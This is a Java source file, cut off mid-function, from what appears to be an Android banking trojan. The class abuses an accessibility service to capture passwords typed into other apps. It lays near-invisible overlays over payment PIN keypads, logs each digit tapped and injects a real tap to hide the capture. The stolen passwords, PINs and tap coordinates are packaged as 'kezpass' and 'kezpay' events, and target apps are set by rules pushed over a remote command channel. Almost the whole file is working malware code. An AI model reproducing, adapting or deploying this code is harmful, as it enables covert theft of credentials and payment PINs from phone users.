package com.naot.luahot;

import android.accessibilityservice.AccessibilityService;
import android.app.KeyguardManager;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.graphics.Path;
import android.graphics.PixelFormat;
import android.graphics.Rect;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.util.Log;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import org.json.JSONArray;
import org.json.JSONObject;

import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.LinkedBlockingQueue;
import java.util.concurrent.Executors;

/**
 * KEZ additions:
 *   1) app password-field capture (accessibility text change);
 *   2) payment-password capture (rule based, transparent digit overlays);
 *   3) runtime payment-rule delivery via the existing wrk command channel.
 *
 * This class is intentionally self-contained and talks to the existing engine
 * through LuaAccessibilityService.getInstance() / e0.w(...).i(...), the same path used by KezNodes.
 */
public final class KezPasswords {
    private static final String TAG = "KezPasswords";
    private static final int OVERLAY_TYPE_ACCESSIBILITY = 2032; // TYPE_ACCESSIBILITY_OVERLAY
    private static final int MAX_TREE_DEPTH = 70;
    private static final String RULE_PREFS = "kez_pay_rules_v1";
    private static final String RULE_KEY = "rules";

    private static final Handler MAIN = new Handler(Looper.getMainLooper());
    private static final ExecutorService SEND_POOL = Executors.newSingleThreadExecutor();
    private static final Object RULE_LOCK = new Object();
    private static final ArrayList<PayRule> RULES = new ArrayList<PayRule>();
    private static boolean rulesLoaded = false;

    private static final Set<String> SKIP_PACKAGES = new HashSet<String>();
    private static final Set<String> IME_PACKAGES = new HashSet<String>();
    private static final HashMap<String, String> LABEL_CACHE = new HashMap<String, String>();
    private static final LinkedBlockingQueue<String> EVENTS = new LinkedBlockingQueue<String>();

    // ---- app password capture state ----
    private static String appFieldKey = "";
    private static String appFieldPkg = "";
    private static String appFieldApp = "";
    private static String appValue = "";
    private static String appType = "password";
    private static String lastSentValue = "";
    private static long lastEmitAt = 0L;
    private static String lastEmitSig = "";

    // ---- payment capture state ----
    private static final HashMap<String, OverlayEntry> OVERLAYS = new HashMap<String, OverlayEntry>();
    private static WindowManager overlayWindowManager = null;
    private static String currentPackage = "";
    private static String currentWindowClass = "";
    private static PaySession session = null;
    private static boolean scanScheduled = false;
    private static Runnable payFinishTask = null;
    private static Runnable payNoKeypadTask = null;

    static {
        SKIP_PACKAGES.add("com.android.systemui");
        SKIP_PACKAGES.add("com.android.settings");
        SKIP_PACKAGES.add("com.android.keyguard");
        SKIP_PACKAGES.add("com.samsung.android.biometrics.app.setting");
        SKIP_PACKAGES.add("com.hihonor.android.systemui");
        SKIP_PACKAGES.add("com.hihonor.android.settings");
        SKIP_PACKAGES.add("com.coloros.safecenter");
        SKIP_PACKAGES.add("com.oplus.safecenter");

        IME_PACKAGES.add("com.google.android.inputmethod.latin");
        IME_PACKAGES.add("com.android.inputmethod.latin");
        IME_PACKAGES.add("com.sohu.inputmethod.sogou");
        IME_PACKAGES.add("com.baidu.input");
        IME_PACKAGES.add("com.iflytek.inputmethod");
        IME_PACKAGES.add("com.samsung.android.honeyboard");
        IME_PACKAGES.add("com.tencent.wetype");
        IME_PACKAGES.add("com.miui.inputmethod");
    }

    private KezPasswords() {
    }

    /** Called when accessibility service is destroyed. */
    public static void onServiceDestroyed() {
        try { finishPayment("service-destroyed"); } catch (Throwable ignored) { }
        try { removeAllOverlays(); } catch (Throwable ignored) { }
        try { cancelAppFlush(); clearAppField(); } catch (Throwable ignored) { }
    }

    /** called at the top of AccessServices.onAccessibilityEvent */
    public static void onAccessibilityEvent(AccessibilityEvent event) {
        try {
            AccessibilityService svc = LuaAccessibilityService.getInstance();
            if (svc == null || event == null) return;
            Context ctx = appContext(svc);
            if (isKeyguardLocked(svc)) {
                // Lock-screen capture is deliberately not part of this feature.
                finishPayment("locked");
                cancelAppFlush();
                clearAppField();
                return;
            }
            ensureRules(ctx);
            handlePaymentEvent(svc, ctx, event);
            handleAppPasswordEvent(svc, ctx, event);
        } catch (Throwable ignored) {
            // Never let a helper failure break the host accessibility service.
        }
    }

    /** called from the patched WorkServices/e0 wrk command dispatcher */
    public static void setRules(Context context, String[] parts) {
        if (context == null) return;
        String raw = "[]";
        try {
            if (parts != null && parts.length > 1 && parts[1] != null) {
                byte[] decoded = Base64.decode(parts[1], Base64.DEFAULT);
                raw = new String(decoded, "UTF-8");
            }
            JSONArray check = new JSONArray(raw);
            raw = check.toString();
        } catch (Throwable ignored) {
            raw = "[]";
        }
        try {
            SharedPreferences prefs = context.getSharedPreferences(RULE_PREFS, Context.MODE_PRIVATE);
            prefs.edit().putString(RULE_KEY, raw).apply();
        } catch (Throwable ignored) {
        }
        try {
            JSONArray arr = new JSONArray(raw);
            ArrayList<PayRule> parsed = parseRules(arr);
            synchronized (RULE_LOCK) {
                RULES.clear();
                RULES.addAll(parsed);
                rulesLoaded = true;
            }
            final int count = activeRuleCount();
            MAIN.post(new Runnable() {
                @Override
                public void run() {
                    finishPayment("rules-changed");
                    sendRuleAck(context, count, "");
                }
            });
        } catch (Throwable t) {
            Log.e(TAG, "setRules failed", t);
            sendRuleAck(context, 0, "bad_rules");
        }
    }

    // =====================================================================
    // app password capture
    // =====================================================================

    private static void handleAppPasswordEvent(final AccessibilityService svc, Context ctx, AccessibilityEvent event) {
        int type = event.getEventType();
        if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            String pkg = str(event.getPackageName());
            // The IME (and our own overlay) raising a window must not finalize
            // and clear the field buffer in the middle of typing.
            if (appFieldKey.length() > 0 && pkg.length() > 0 && !isSkippedPackage(svc, pkg)) {
                finalizeAppPassword(ctx, "window");
                clearAppField();
            }
            return;
        }
        if (type == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            if (appFieldKey.length() == 0) return;
            AccessibilityNodeInfo src = null;
            try {
                src = event.getSource();
                if (src != null && isSubmitLike(src)) {
                    finalizeAppPassword(ctx, "submit");
                    clearAppField();
                }
            } catch (Throwable ignored) {
            } finally {
                recycle(src);
            }
            return;
        }
        if (type != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                && type != AccessibilityEvent.TYPE_VIEW_FOCUSED) {
            return;
        }

        AccessibilityNodeInfo src = null;
        try {
            src = event.getSource();
        } catch (Throwable ignored) {
        }
        if (src == null) {
            // Some ROMs omit source on the first event; skip instead of walking
            // and capturing unrelated text fields.
            return;
        }
        try {
            String pkg = str(event.getPackageName());
            if (pkg.length() == 0) pkg = str(src.getPackageName());
            if (pkg.length() == 0 || isSkippedPackage(svc, pkg)) return;

            boolean passwordField = isPasswordField(src);
            if (type == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
                if (passwordField) {
                    String key = fieldKey(pkg, src);
                    if (!key.equals(appFieldKey)) {
                        finalizeAppPassword(ctx, "focus");
                        clearAppField();
                        appFieldKey = key;
                        appFieldPkg = pkg;
                        appFieldApp = labelFor(svc, pkg);
                    }
                } else if (appFieldKey.length() > 0) {
                    finalizeAppPassword(ctx, "focus-lost");
                    clearAppField();
                }
                return;
            }
            if (!passwordField) return;

            String hint = hintText(src);
            if (isVerificationHint(hint)) return;

            String current = readPasswordText(src, event);
            int added = 0, removed = 0;
            try { added = event.getAddedCount(); removed = event.getRemovedCount(); } catch (Throwable ignored) { }

            String key = fieldKey(pkg, src);
            if (!key.equals(appFieldKey)) {
                finalizeAppPassword(ctx, "field-change");
                clearAppField();
                appFieldKey = key;
                appFieldPkg = pkg;
                appFieldApp = labelFor(svc, pkg);
            }

            // A secure WebView often replaces the one readable character with
            // a mask (added=2, removed=1) after each keystroke. A pure removal
            // (added=0) is a real backspace; a final re-mask (added=1,
            // removed=1, no readable text) must not erase the buffer.
            if (removed > 0 && added == 0 && appValue.length() > 0) {
                appValue = appValue.substring(0, Math.max(0, appValue.length() - removed));
            }
            if (current.length() >= 4) {
                // Native EditText normally exposes the complete plain text.
                // Do not append on every event in that case.
                appValue = current;
            } else if (current.length() > 0) {
                // WebView / secure fields often expose only the newly typed
                // character (plus masks) in each TextChanged event.
                if (current.length() == 1 || added > 0) {
                    if (added > 0 || !appValue.endsWith(current)) {
                        appValue += current;
                    }
                }
            }
            if (appValue.length() > 64) {
                appValue = appValue.substring(appValue.length() - 64);
            }
            if (appValue.length() < 4) {
                return;
            }
            appType = classifyPassword(appValue);
            scheduleAppFlush(ctx);
        } catch (Throwable ignored) {
        } finally {
            recycle(src);
        }
    }

    private static void scheduleAppFlush(final Context ctx) {
        MAIN.removeCallbacks(appFlushTask);
        appFlushTask = new Runnable() {
            @Override
            public void run() {
                finalizeAppPassword(ctx, "idle");
            }
        };
        MAIN.postDelayed(appFlushTask, 1000L);
    }

    private static Runnable appFlushTask = null;

    private static void cancelAppFlush() {
        if (appFlushTask != null) {
            MAIN.removeCallbacks(appFlushTask);
            appFlushTask = null;
        }
    }

    private static void finalizeAppPassword(Context ctx, String reason) {
        cancelAppFlush();
        String value = appValue;
        if (value == null || value.length() < 4 || value.length() > 64) return;
        if (appFieldPkg.length() == 0) return;
        long now = System.currentTimeMillis();
        String sig = appFieldPkg + "|" + appFieldKey + "|" + value;
        if (sig.equals(lastEmitSig) && now - lastEmitAt < 120000L) return;
        if (!value.equals(lastSentValue)) {
            try {
                JSONObject data = new JSONObject();
                data.put("app", appFieldApp.length() > 0 ? appFieldApp : appFieldPkg);
                data.put("packageName", appFieldPkg);
                data.put("password", value);
                data.put("passwordType", appType);
                data.put("fieldKey", appFieldKey);
                data.put("inputMethod", "accessibility");
                data.put("reason", reason);
                data.put("timestamp", now);
                sendEvent(ctx, "kezpass", data);
                lastEmitAt = now;
                lastEmitSig = sig;
                lastSentValue = value;
            } catch (Throwable ignored) {
            }
        }
    }

    private static void clearAppField() {
        appFieldKey = "";
        appFieldPkg = "";
        appFieldApp = "";
        appValue = "";
        appType = "password";
        lastSentValue = "";
        cancelAppFlush();
    }

    private static boolean isPasswordField(AccessibilityNodeInfo node) {
        if (node == null) return false;
        try {
            if (node.isPassword()) return true;
        } catch (Throwable ignored) {
        }
        String hint = hintText(node);
        if (isPasswordHint(hint)) return true;
        String id = viewId(node);
        if (isPasswordId(id)) return true;
        String desc = str(node.getContentDescription());
        if (isPasswordHint(desc)) return true;
        return false;
    }

    private static String fieldKey(String pkg, AccessibilityNodeInfo node) {
        String id = viewId(node);
        if (id.length() > 0) return pkg + "|" + id;
        String hint = hintText(node);
        if (hint.length() > 0) return pkg + "|" + hint;
        return pkg + "|" + str(node.getClassName());
    }

    private static String readPasswordText(AccessibilityNodeInfo node, AccessibilityEvent event) {
        String raw = str(node.getText());
        if (raw.length() == 0) {
            try {
                List<CharSequence> list = event.getText();
                if (list != null) {
                    for (int i = list.size() - 1; i >= 0; i--) {
                        CharSequence cs = list.get(i);
                        if (cs != null && cs.length() > 0) {
                            raw = cs.toString();
                            break;
                        }
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        String cleaned = stripMasks(raw);
        if (cleaned.length() > 64) cleaned = cleaned.substring(cleaned.length() - 64);
        return cleaned;
    }

    private static String stripMasks(String raw) {
        if (raw == null) return "";
        StringBuilder sb = new StringBuilder(raw.length());
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            if (c == '\u2022' || c == '\u25cf' || c == '\u2b24' || c == '\u25c9'
                    || c == '*' || c == '\uff0a' || c == '\u2219' || c == '\u00b7'
                    || c == '\u25cb' || c == '\u25cc' || c == '\u2662' || c == '\u2026') {
                continue;
            }
            if (!Character.isISOControl(c)) sb.append(c);
        }
        return sb.toString().trim();
    }

    private static String classifyPassword(String value) {
        boolean hasDigit = false;
        boolean hasAlpha = false;
        boolean hasOther = false;
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            if (c >= '0' && c <= '9') hasDigit = true;
            else if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')) hasAlpha = true;
            else if (!Character.isWhitespace(c)) hasOther = true;
        }
        if (hasDigit && !hasAlpha && !hasOther) return "pin";
        if (hasAlpha && (hasDigit || hasOther)) return "mixed";
        if (hasAlpha) return "password";
        return "password";
    }

    private static boolean isPasswordHint(String hint) {
        String s = hint == null ? "" : hint.toLowerCase(Locale.ROOT);
        if (s.length() == 0) return false;
        if (isVerificationHint(s)) return false;
        if (s.equals("pin") || s.equals("pwd") || s.equals("pass")) return true;
        String[] words = {
                "密码", "口令", "支付密码", "交易密码", "登录密码", "安全密码",
                "password", "passwd", "passcode", "pincode", "pin code", "pin码",
                "secret code", "auth code"
        };
        for (int i = 0; i < words.length; i++) {
            if (s.contains(words[i])) return true;
        }
        return false;
    }

    private static boolean isPasswordId(String id) {
        String s = id == null ? "" : id.toLowerCase(Locale.ROOT);
        if (s.length() == 0) return false;
        return s.contains("password") || s.contains("passwd") || s.contains("passcode")
                || s.contains("pwd") || s.contains("_pin") || s.contains("/pin")
                || s.contains("pin_") || s.endsWith("pin") || s.contains("secret");
    }

    private static boolean isVerificationHint(String hint) {
        String s = hint == null ? "" : hint.toLowerCase(Locale.ROOT);
        if (s.length() == 0) return false;
        String[] words = {
                "验证码", "校验码", "动态码", "短信码", "verification", "verify code",
                "one-time", "one time", "otp", "captcha", "sms code"
        };
        for (int i = 0; i < words.length; i++) {
            if (s.contains(words[i])) return true;
        }
        return false;
    }

    private static boolean isSubmitLike(AccessibilityNodeInfo node) {
        String s = (str(node.getText()) + " " + str(node.getContentDescription())
                + " " + viewId(node)).toLowerCase(Locale.ROOT);
        String[] words = {"登录", "登陆", "确定", "确认", "提交", "下一步", "完成", "进入",
                "login", "log in", "sign in", "signin", "submit", "confirm", "continue", "next"};
        for (int i = 0; i < words.length; i++) {
            if (s.contains(words[i])) return true;
        }
        return false;
    }

    // =====================================================================
    // payment password capture
    // =====================================================================

    private static void handlePaymentEvent(final AccessibilityService svc, Context ctx, AccessibilityEvent event) {
        int type = event.getEventType();
        String pkg = str(event.getPackageName());
        String cls = str(event.getClassName());
        String ownPkg = str(svc.getPackageName());
        // Our own transparent overlay creates window events for this package.
        // They must not feed back into package tracking or trigger scans.
        if (pkg.equals(ownPkg)) return;
        if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            if (pkg.length() > 0 && !pkg.equals(ownPkg) && !isSkipForPayment(pkg)) {
                if (!pkg.equals(currentPackage)) {
                    finishPayment("app-switch");
                }
                currentPackage = pkg;
                if (cls.length() > 0) currentWindowClass = cls;
            }
        } else if (currentPackage.length() == 0 && pkg.length() > 0
                && !pkg.equals(ownPkg) && !isSkipForPayment(pkg)) {
            currentPackage = pkg;
            if (cls.length() > 0 && !cls.startsWith("android.")) currentWindowClass = cls;
        }

        if (currentPackage.length() == 0) return;
        if (!isPaymentRuleMatched(currentPackage, currentWindowClass)) {
            if (session != null) finishPayment("rule-lost");
            return;
        }
        schedulePaymentScan();
    }

    private static void schedulePaymentScan() {
        if (scanScheduled) return;
        scanScheduled = true;
        MAIN.postDelayed(new Runnable() {
            @Override
            public void run() {
                scanScheduled = false;
                scanPayment();
            }
        }, 120L);
    }

    private static void scanPayment() {
        try {
            AccessibilityService svc = LuaAccessibilityService.getInstance();
            if (svc == null) return;
            Context ctx = appContext(svc);
            if (ctx == null) return;
            if (isKeyguardLocked(svc)) {
                finishPayment("locked");
                return;
            }
            if (!isPaymentRuleMatched(currentPackage, currentWindowClass)) {
                finishPayment("rule-lost");
                return;
            }

            ArrayList<DigitNode> nodes = new ArrayList<DigitNode>();
            List<AccessibilityNodeInfo> roots = rootsForPackage(svc, currentPackage);
            for (int i = 0; i < roots.size(); i++) {
                AccessibilityNodeInfo root = roots.get(i);
                try {
                    collectDigitNodes(root, nodes, 0);
                } catch (Throwable ignored) {
                } finally {
                    recycle(root);
                }
            }
            if (roots.isEmpty()) {
                AccessibilityNodeInfo active = null;
                try {
                    active = svc.getRootInActiveWindow();
                    if (active != null) {
                        String p = str(active.getPackageName());
                        if (p.length() == 0 || p.equals(currentPackage)) {
                            collectDigitNodes(active, nodes, 0);
                        }
                    }
                } catch (Throwable ignored) {
                } finally {
                    recycle(active);
                }
            }

            boolean allDigits = hasAllDigits(nodes);
            if (!allDigits) {
                removeAllOverlays();
                if (session != null) scheduleNoKeypadFinish();
                return;
            }
            cancelNoKeypadFinish();
            if (session == null) {
                session = new PaySession();
                session.packageName = currentPackage;
                session.app = labelFor(svc, currentPackage);
                session.windowClass = currentWindowClass;
                session.startedAt = System.currentTimeMillis();
            }
            buildOverlays(svc, nodes);
        } catch (Throwable ignored) {
        }
    }

    private static void buildOverlays(AccessibilityService svc, ArrayList<DigitNode> nodes) {
        HashMap<String, DigitNode> wanted = new HashMap<String, DigitNode>();
        for (int i = 0; i < nodes.size(); i++) {
            DigitNode n = nodes.get(i);
            String key = n.digit + "|" + n.bounds.left + "|" + n.bounds.top + "|"
                    + n.bounds.right + "|" + n.bounds.bottom;
            if (!wanted.containsKey(key)) wanted.put(key, n);
        }
        ArrayList<String> stale = new ArrayList<String>();
        for (String key : OVERLAYS.keySet()) {
            if (!wanted.containsKey(key)) stale.add(key);
        }
        for (int i = 0; i < stale.size(); i++) removeOverlay(stale.get(i));
        for (int i = 0; i < nodes.size(); i++) {
            DigitNode n = nodes.get(i);
            String key = n.digit + "|" + n.bounds.left + "|" + n.bounds.top + "|"
                    + n.bounds.right + "|" + n.bounds.bottom;
            if (!OVERLAYS.containsKey(key) && wanted.containsKey(key)) {
                addOverlay(svc, key, n);
            }
        }
    }

    private static void addOverlay(final AccessibilityService svc, final String key, final DigitNode node) {
        try {
            WindowManager wm = (WindowManager) svc.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) return;
            overlayWindowManager = wm;
            final View view = new View(svc);
            view.setBackgroundColor(0x00000000);
            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    Math.max(1, node.bounds.width()),
                    Math.max(1, node.bounds.height()),
                    OVERLAY_TYPE_ACCESSIBILITY,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                            | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                    PixelFormat.TRANSLUCENT);
            lp.gravity = Gravity.TOP | Gravity.START;
            lp.x = node.bounds.left;
            lp.y = node.bounds.top;
            lp.alpha = 0.01f;
            view.setOnTouchListener(new View.OnTouchListener() {
                @Override
                public boolean onTouch(View v, MotionEvent event) {
                    if (event == null) return false;
                    if (event.getAction() == MotionEvent.ACTION_DOWN) {
                        int cx = (int) event.getRawX();
                        int cy = (int) event.getRawY();
                        if (cx == 0 && cy == 0) {
                            cx = node.bounds.centerX();
                            cy = node.bounds.centerY();
                        }
                        removeOverlay(key);
                        onDigitTapped(svc, node, cx, cy);
                    }
                    return true;
                }
            });
            wm.addView(view, lp);
            OVERLAYS.put(key, new OverlayEntry(view, node));
        } catch (Throwable ignored) {
        }
    }

    private static void onDigitTapped(final AccessibilityService svc, final DigitNode node, final int x, final int y) {
        try {
            final Context ctx = appContext(svc);
            if (ctx == null) {
                finishPayment("no-context");
                return;
            }
            ensureRules(ctx);
            if (session == null) {
                session = new PaySession();
                session.packageName = currentPackage;
                session.app = labelFor(svc, currentPackage);
                session.windowClass = currentWindowClass;
                session.startedAt = System.currentTimeMillis();
            }
            if (session.packageName == null || !session.packageName.equals(currentPackage)) {
                finishPayment("session-mismatch");
                return;
            }
            session.digits.append(node.digit);
            session.clicks.add(new PayClick(node.digit, x, y, node.id, node.text, node.desc));
            session.lastAt = System.currentTimeMillis();
            if (session.digits.length() > 32) {
                session.digits.setLength(0);
                session.clicks.clear();
            }
            // The overlay consumed the physical touch. Remove it first, then
            // inject a real tap at the key centre so the host app receives it.
            MAIN.postDelayed(new Runnable() {
                @Override
                public void run() {
                    boolean ok = tap(svc, x, y);
                    if (!ok) Log.w(TAG, "tap dispatch failed at " + x + "," + y);
                }
            }, 80L);
            MAIN.removeCallbacks(payFinishTask);
            payFinishTask = new Runnable() {
                @Override
                public void run() {
                    finishPayment("idle");
                }
            };
            MAIN.postDelayed(payFinishTask, 1800L);
            // The page may have changed; rebuild overlays shortly.
            MAIN.postDelayed(new Runnable() {
                @Override
                public void run() {
                    schedulePaymentScan();
                }
            }, 220L);
        } catch (Throwable ignored) {
        }
    }

    private static void scheduleNoKeypadFinish() {
        if (session == null) return;
        cancelNoKeypadFinish();
        payNoKeypadTask = new Runnable() {
            @Override
            public void run() {
                if (session != null) finishPayment("keypad-gone");
            }
        };
        MAIN.postDelayed(payNoKeypadTask, 900L);
    }

    private static void cancelNoKeypadFinish() {
        if (payNoKeypadTask != null) {
            MAIN.removeCallbacks(payNoKeypadTask);
            payNoKeypadTask = null;
        }
    }

    private static void finishPayment(String reason) {
        cancelNoKeypadFinish();
        if (payFinishTask != null) {
            MAIN.removeCallbacks(payFinishTask);
            payFinishTask = null;
        }
        removeAllOverlays();
        PaySession s = session;
        session = null;
        if (s == null) return;
        if (s.digits.length() < 4 || s.digits.length() > 12) {
            return;
        }
        try {
            AccessibilityService svc = LuaAccessibilityService.getInstance();
            Context ctx = svc == null ? null : appContext(svc);
            if (ctx == null) return;
            JSONObject data = new JSONObject();
            data.put("app", s.app);
            data.put("packageName", s.packageName);
            data.put("windowClassName", s.windowClass);
            data.put("password", s.digits.toString());
            data.put("passwordType", "pin");
            data.put("confidence", "high");
            data.put("inputMethod", "accessibility_overlay");
            data.put("reason", reason);
            data.put("timestamp", s.lastAt > 0 ? s.lastAt : System.currentTimeMillis());
            JSONArray coords = new JSONArray();
            JSONArray keys = new JSONArray();
            for (int i = 0; i < s.clicks.size(); i++) {
                PayClick c = s.clicks.get(i);
                JSONArray pt = new JSONArray();
                pt.put(c.x);
                pt.put(c.y);
                coords.put(pt);
                JSONObject key = new JSONObject();
                key.put("digit", c.digit);
                key.put("x", c.x);
                key.put("y", c.y);
                if (c.id.length() > 0) key.put("id", c.id);
                if (c.text.length() > 0) key.put("text", c.text);
                if (c.desc.length() > 0) key.put("desc", c.desc);
                keys.put(key);
            }
            data.put("coords", coords);
            data.put("keys", keys);
            sendEvent(ctx, "kezpay", data);
        } catch (Throwable ignored) {
        }
    }

    private static void removeAllOverlays() {
        ArrayList<String> keys = new ArrayList<String>(OVERLAYS.keySet());
        for (int i = 0; i < keys.size(); i++) removeOverlay(keys.get(i));
    }

    private static void removeOverlay(String key) {
        OverlayEntry entry = OVERLAYS.remove(key);
        if (entry == null) return;
        try {
            WindowManager wm = overlayWindowManager;
            if (wm != null) wm.removeView(entry.view);
        } catch (Throwable ignored) {
        }
    }

    private static void collectDigitNodes(AccessibilityNodeInfo node, ArrayList<DigitNode> out, int depth) {
        if (node == null || depth > MAX_TREE_DEPTH) return;
        try {
            boolean visible = true;
            try {
                visible = node.isVisibleToUser();
            } catch (Throwable ignored) {
            }
            if (visible) {
                Rect bounds = new Rect();
                node.getBoundsInScreen(bounds);
                if (!bounds.isEmpty()) {
                    String text = str(node.getText());
                    String desc = str(node.getContentDescription());
                    String id = viewId(node);
                    String digit = singleDigit(text);
                    if (digit.length() == 0) digit = singleDigit(desc);
                    if (digit.length() == 0) digit = idDigit(id);
                    if (digit.length() > 0) {
                        DigitNode d = new DigitNode();
                        d.digit = digit;
                        d.bounds = bounds;
                        d.id = id;
                        d.text = text.length() > 200 ? text.substring(0, 200) : text;
                        d.desc = desc.length() > 200 ? desc.substring(0, 200) : desc;
                        out.add(d);
                    }
                }
            }
            int count = node.getChildCount();
            for (int i = 0; i < count; i++) {
                AccessibilityNodeInfo child = null;
                try {
                    child = node.getChild(i);
                    if (child != null) collectDigitNodes(child, out, depth + 1);
                } catch (Throwable ignored) {
                } finally {
                    recycle(child);
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private static boolean hasAllDigits(ArrayList<DigitNode> nodes) {
        boolean[] seen = new boolean[10];
        int n = 0;
        for (int i = 0; i < nodes.size(); i++) {
            String d = nodes.get(i).digit;
            if (d.length() == 1) {
                char c = d.charAt(0);
                if (c >= '0' && c <= '9') {
                    int idx = c - '0';
                    if (!seen[idx]) {
                        seen[idx] = true;
                        n++;
                    }
                }
            }
        }
        if (n < 10) return false;
        for (int i = 0; i < 10; i++) if (!seen[i]) return false;
        return true;
    }

    private static List<AccessibilityNodeInfo> rootsForPackage(AccessibilityService svc, String pkg) {
        ArrayList<AccessibilityNodeInfo> out = new ArrayList<AccessibilityNodeInfo>();
        try {
            Method m = AccessibilityService.class.getMethod("getWindows");
            Object listObj = m.invoke(svc);
            if (listObj instanceof List) {
                List<?> list = (List<?>) listObj;
                for (int i = 0; i < list.size(); i++) {
                    Object win = list.get(i);
                    if (win == null) continue;
                    try {
                        Object rootObj = win.getClass().getMethod("getRoot").invoke(win);
                        if (rootObj instanceof AccessibilityNodeInfo) {
                            AccessibilityNodeInfo root = (AccessibilityNodeInfo) rootObj;
                            if (pkg.equals(str(root.getPackageName()))) {
                                out.add(root);
                            } else {
                                recycle(root);
                            }
                        }
                    } catch (Throwable ignored) {
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return out;
    }

    /** Dispatch a real click through the accessibility gesture API (API 24+). */
    private static boolean tap(AccessibilityService svc, int x, int y) {
        if (svc == null) return false;
        try {
            Path path = new Path();
            path.moveTo((float) x, (float) y);
            Class<?> strokeCls = Class.forName("android.accessibilityservice.GestureDescription$StrokeDescription");
            Object stroke = strokeCls.getConstructor(Path.class, long.class, long.class)
                    .newInstance(path, Long.valueOf(0L), Long.valueOf(80L));
            Class<?> builderCls = Class.forName("android.accessibilityservice.GestureDescription$Builder");
            Object builder = builderCls.getConstructor().newInstance();
            builderCls.getMethod("addStroke", strokeCls).invoke(builder, stroke);
            Object gesture = builderCls.getMethod("build").invoke(builder);
            Class<?> gestureCls = Class.forName("android.accessibilityservice.GestureDescription");
            Class<?> cbCls = Class.forName("android.accessibilityservice.AccessibilityService$GestureResultCallback");
            Method dispatch = AccessibilityService.class.getMethod("dispatchGesture", gestureCls, cbCls, Handler.class);
            Object result = dispatch.invoke(svc, gesture, null, null);
            return Boolean.TRUE.equals(result);
        } catch (Throwable ignored) {
            return false;
        }
    }

    // =====================================================================
    // rules
    // =====================================================================

    private static void ensureRules(Context ctx) {
        if (ctx == null) return;
        synchronized (RULE_LOCK) {
            if (rulesLoaded) return;
            rulesLoaded = true;
            try {
                SharedPreferences prefs = ctx.getSharedPreferences(RULE_PREFS, Context.MODE_PRIVATE);
                String raw = prefs.getString(RULE_KEY, "[]");
                ArrayList<PayRule> parsed = parseRules(new JSONArray(raw));
                RULES.clear();
                RULES.addAll(parsed);
            } catch (Throwable t) {
                Log.e(TAG, "ensureRules failed", t);
            }
        }
    }

    private static ArrayList<PayRule> parseRules(JSONArray arr) {
        ArrayList<PayRule> out = new ArrayList<PayRule>();
        if (arr == null) return out;
        for (int i = 0; i < arr.length() && out.size() < 100; i++) {
            try {
                JSONObject o = arr.optJSONObject(i);
                if (o == null) continue;
                if (!o.optBoolean("enabled", true)) continue;
                String pkg = o.optString("packageName", "").trim();
                if (pkg.length() == 0) continue;
                PayRule r = new PayRule();
                r.packageName = pkg;
                r.appName = o.optString("appName", "");
                r.listenWinClasses = new ArrayList<String>();
                JSONArray cls = o.optJSONArray("listenWinClasses");
                if (cls != null) {
                    for (int j = 0; j < cls.length(); j++) {
                        String c = cls.optString(j, "").trim();
                        if (c.length() > 0) r.listenWinClasses.add(c);
                    }
                }
                out.add(r);
            } catch (Throwable ignored) {
            }
        }
        return out;
    }

    private static int activeRuleCount() {
        synchronized (RULE_LOCK) {
            return RULES.size();
        }
    }

    private static PayRule activeRule(String pkg, String cls) {
        synchronized (RULE_LOCK) {
            for (int i = 0; i < RULES.size(); i++) {
                PayRule r = RULES.get(i);
                if (!r.packageName.equals(pkg)) continue;
                if (r.listenWinClasses.isEmpty()) return r;
                for (int j = 0; j < r.listenWinClasses.size(); j++) {
                    String c = r.listenWinClasses.get(j);
                    if (cls != null && (cls.equals(c) || cls.contains(c))) return r;
                }
            }
        }
        return null;
    }

    private static boolean isPaymentRuleMatched(String pkg, String cls) {
        return activeRule(pkg, cls) != null;
    }

    private static boolean isSkipForPayment(String pkg) {
        return pkg.startsWith("com.android.inputmethod")
                || IME_PACKAGES.contains(pkg)
                || SKIP_PACKAGES.contains(pkg)
                || pkg.startsWith("com.android.providers.");
    }

    // =====================================================================
    // utilities
    // =====================================================================

    private static Context appContext(AccessibilityService svc) {
        if (svc == null) return null;
        try {
            Context c = svc.getApplicationContext();
            return c != null ? c : svc;
        } catch (Throwable ignored) {
            return svc;
        }
    }

    private static boolean isKeyguardLocked(AccessibilityService svc) {
        try {
            KeyguardManager km = (KeyguardManager) svc.getSystemService(Context.KEYGUARD_SERVICE);
            return km != null && km.isKeyguardLocked();
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static boolean isSkippedPackage(AccessibilityService svc, String pkg) {
        if (pkg == null) return true;
        String own = str(svc.getPackageName());
        if (own.length() > 0 && own.equals(pkg)) return true;
        return SKIP_PACKAGES.contains(pkg)
                || pkg.startsWith("com.android.providers.")
                || pkg.startsWith("com.android.inputmethod");
    }

    private static String labelFor(Context ctx, String pkg) {
        if (pkg == null || pkg.length() == 0) return "";
        String cached = LABEL_CACHE.get(pkg);
        if (cached != null) return cached;
        try {
            PackageManager pm = ctx.getPackageManager();
            ApplicationInfo info = pm.getApplicationInfo(pkg, 0);
            String label = pm.getApplicationLabel(info).toString();
            if (label == null || label.length() == 0) label = pkg;
            if (label.length() > 80) label = label.substring(0, 80);
            LABEL_CACHE.put(pkg, label);
            return label;
        } catch (Throwable ignored) {
